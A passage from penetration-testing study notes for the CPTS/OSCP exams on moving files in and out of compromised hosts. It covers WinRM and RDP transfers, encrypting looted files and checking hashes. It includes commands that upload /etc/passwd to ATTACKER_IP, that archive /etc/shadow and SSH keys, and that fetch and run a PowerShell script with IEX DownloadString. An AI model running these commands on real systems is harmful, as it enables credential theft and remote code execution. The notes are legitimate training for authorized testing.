# ── TARGET MACHINE ────────────────────────────────────────────
python3 -c 'import requests;requests.post("http://ATTACKER_IP:8000/upload",files={"files":open("/etc/passwd","rb")})'
```

The same, spelled out:

```python
import requests                                   # HTTP library (NOT built into Python — see below)
url = "http://ATTACKER_IP:8000/upload"            # uploadserver's upload page
file = open("/etc/passwd", "rb")                  # open the file in binary mode
r = requests.post(url, files={"files": file})     # send it as a form upload, field name "files"
```

> **Correction to the HTB text:** HTB's spelled-out version defines `URL` but then uses `url`. Python names are case-sensitive, so it fails with `NameError`. Use the same name in both places, as above.  
> **`ModuleNotFoundError: No module named 'requests'`:** `requests` is an add-on library, often missing on servers. Use `curl -F` (§5), netcat (§7) or base64 instead.

---

## 9. PowerShell Remoting (WinRM) — Windows to Windows

When HTTP, HTTPS and SMB are all blocked between two Windows hosts but **WinRM (5985/5986)** is open, a PowerShell session can copy files both ways. Typical use: you control one Windows host (e.g. DC01) and need a file on or from another (DATABASE01) inside the network.

**You need:** local admin on the destination, membership of _Remote Management Users_, or explicit remoting rights.

```powershell
# ── TARGET MACHINE (PowerShell on DC01) ───────────────────────
Test-NetConnection -ComputerName DATABASE01 -Port 5985      # TcpTestSucceeded : True = WinRM reachable

# Session as the CURRENT user (if it already has rights on DATABASE01)
$Session = New-PSSession -ComputerName DATABASE01

# …or with other credentials (works in a reverse shell — no password prompt)
$pass = ConvertTo-SecureString 'Password123!' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\administrator', $pass)
$Session = New-PSSession -ComputerName DATABASE01 -Credential $cred

# Copy TO the remote host
Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
# Copy FROM the remote host
Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session

Remove-PSSession $Session        # close when done
```

> **From your Linux machine** you don't need this: `evil-winrm` has `upload` / `download` built in (§3).

---

## 10. RDP — copy-paste and shared drives

With an RDP session you can **copy-paste files** (`+clipboard`, not always reliable), or **share a folder** from your machine into the session. It shows up on the target as `\\tsclient\<name>`.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
xfreerdp /v:TARGET_IP /d:HTB /u:administrator /p:'Password0@' /cert:ignore +clipboard /drive:linux,/home/kali/share
#   newer Kali: xfreerdp3 — same options
rdesktop TARGET_IP -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/kali/share'
```

On the target, open **`\\tsclient\linux`** in Explorer (or `copy \\tsclient\linux\file.exe C:\Windows\Temp\` in cmd). Files go **both ways** through that folder. From a Windows attack box, `mstsc.exe` does the same: _Local Resources → More… → Drives_.

> **Defender works on that shared folder too.** If the target's antivirus sees a tool (e.g. mimikatz) in `\\tsclient\…`, it may **delete it from your own machine**. Share a folder holding only what you need, and keep copies elsewhere. Only your RDP session can see the shared drive. Other users on the target can't.

---

## 11. Protected Transfers — encrypt sensitive loot

Loot like `NTDS.dit`, SAM hives, password files and user lists is the client's most sensitive data. Over plain HTTP, FTP, SMB or netcat anyone on the network path can read it. **Use an encrypted channel** (HTTPS uploadserver §5, `scp`/SSH §6), or **encrypt the file before moving it** when you can't.

> **Exam relevance:** rarely required to get a flag, but it's professional practice and worth a line in the CPTS report (methodology / data handling). Real engagements: **don't exfiltrate PII, card data or trade secrets** unless the client asks. To test data-loss controls, use a dummy file that looks like the real data.

> **Password per engagement:** use a strong, **unique** password for each client, so one leaked password doesn't open every client's files.

### Linux — openssl

```bash
# ── TARGET MACHINE — encrypt ──────────────────────────────────
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/shadow -out shadow.enc            # prompts for a password
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/shadow -out shadow.enc -pass pass:'Str0ng-Uniq3!'   # no prompt

# Many files: archive and encrypt in one go, nothing unencrypted written to disk
tar czf - /home/*/.ssh /etc/shadow 2>/dev/null | openssl enc -aes256 -iter 100000 -pbkdf2 -pass pass:'Str0ng-Uniq3!' -out /tmp/loot.enc

# ── ATTACKER MACHINE — decrypt (same options + -d) ────────────
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in shadow.enc -out shadow
openssl enc -d -aes256 -iter 100000 -pbkdf2 -pass pass:'Str0ng-Uniq3!' -in loot.enc | tar xzf -
```

|Option|Means|
|---|---|
|`-aes256`|AES-256-CBC cipher|
|`-pbkdf2 -iter 100000`|Derive the key from the password slowly, which makes brute force expensive. **Decrypt with the same options**, or it fails with `bad decrypt`|
|`-pass pass:'…'`|Password on the command line. Needed when your shell can't answer the prompt (no TTY), but it's visible in `ps` and shell history. Clear it afterwards (`history -c`)|
|`-d`|Decrypt|

### Windows — Invoke-AESEncryption.ps1

A small PowerShell script (HTB's module has the full code; save it in `~/tools` before the exam) that encrypts strings or files with AES-256. Transfer it with any method above, then:

```powershell
# ── TARGET MACHINE (PowerShell) ───────────────────────────────
Import-Module .\Invoke-AESEncryption.ps1
#   or fileless:  IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/Invoke-AESEncryption.ps1')

Invoke-AESEncryption -Mode Encrypt -Key "Str0ng-Uniq3!" -Path C:\Windows\Temp\sam.hive
#   File encrypted to C:\Windows\Temp\sam.hive.aes          ← transfer THIS, delete the plain copy
Invoke-AESEncryption -Mode Decrypt -Key "Str0ng-Uniq3!" -Path .\sam.hive.aes      # decrypt (on Windows)
Invoke-AESEncryption -Mode Encrypt -Key "Str0ng-Uniq3!" -Text "password list…"   # a string → base64 ciphertext
```

**Decrypting the `.aes` file on Kali.** HTB doesn't cover this. Two options:

```bash
# ── ATTACKER MACHINE — option 1: PowerShell for Linux ─────────
sudo apt install powershell
pwsh -c 'Import-Module ./Invoke-AESEncryption.ps1; Invoke-AESEncryption -Mode Decrypt -Key "Str0ng-Uniq3!" -Path ./sam.hive.aes'

# ── ATTACKER MACHINE — option 2: openssl, no PowerShell needed ──
# The script's format: key = SHA-256 of the password · first 16 bytes of the file = IV · AES-256-CBC · zero padding
key=$(echo -n 'Str0ng-Uniq3!' | sha256sum | cut -d' ' -f1)
iv=$(od -An -tx1 -N16 sam.hive.aes | tr -d ' \n')
tail -c +17 sam.hive.aes | openssl enc -d -aes-256-cbc -K "$key" -iv "$iv" -nopad \
  | python3 -c "import sys; sys.stdout.buffer.write(sys.stdin.buffer.read().rstrip(b'\0'))" > sam.hive
md5sum sam.hive          # compare with Get-FileHash -Algorithm MD5 of the original on the target
```

> **Script quirks:** it pads with zero bytes, so a file whose real content **ends** in zero bytes loses them after decryption (option 2 strips them; the script trims text). Hives and archives usually don't end in zeros, but **check the MD5**. On Windows, decryption builds the output name with `-replace ".aes"`, which is a regex where `.` matches any character, so a folder name containing e.g. `caesar` gets mangled. Decrypt in a plain folder like `C:\Windows\Temp`.

---

## 12. Validating a Transfer

Two checks: is it the **right type** of file, and is it **byte-for-byte identical**?

```bash
# ── TARGET MACHINE (Linux) ────────────────────────────────────
file shell
#   shell: ELF 64-bit LSB executable, x86-64 ...   ← a binary, as expected
#   (if it says "ASCII text" or "HTML document", you saved an error page or the HTTP headers)
```

|Where|Command|
|---|---|
|Linux|`md5sum file`|
|Windows PowerShell|`Get-FileHash C:\path\file -Algorithm MD5`|
|Windows cmd|`certutil -hashfile C:\path\file MD5`|

The hashes on both sides must match. Windows prints uppercase, Linux lowercase: same hash.

Also check the **architecture** matches the target (`uname -m` / `systeminfo` → x64 vs x86). A valid file for the wrong architecture still won't run.

---

## Exam Tips (CPTS / OSCP)

- **Host everything yourself.** No GitHub on exam targets: put PowerView, PSUpload.ps1, winPEAS, nc.exe etc. in `~/tools` beforehand.
- **Watch your server log.** No request line means a network problem, not a target problem.
- **Validate with `file` + MD5** before blaming the exploit.
- **SMB share is the Windows workhorse**: download, run from the share and upload loot, all without a download tool. Blocked guest access → `-username/-password` + `net use`.
- **Web shell / blind command?** Use one-liners: `powershell -c "(New-Object Net.WebClient).DownloadFile(…)"`, `certutil`, or an FTP command file.
- **`/tmp` noexec → `/dev/shm`.** **`C:\Temp` missing → `C:\Windows\Temp`.**
- **None of these methods are restricted on OSCP.** They are manual tools, not Metasploit.
- **Clean up** what you transferred at the end, and list it in the report (Changes / Host Cleanup appendix → [[reporting]]).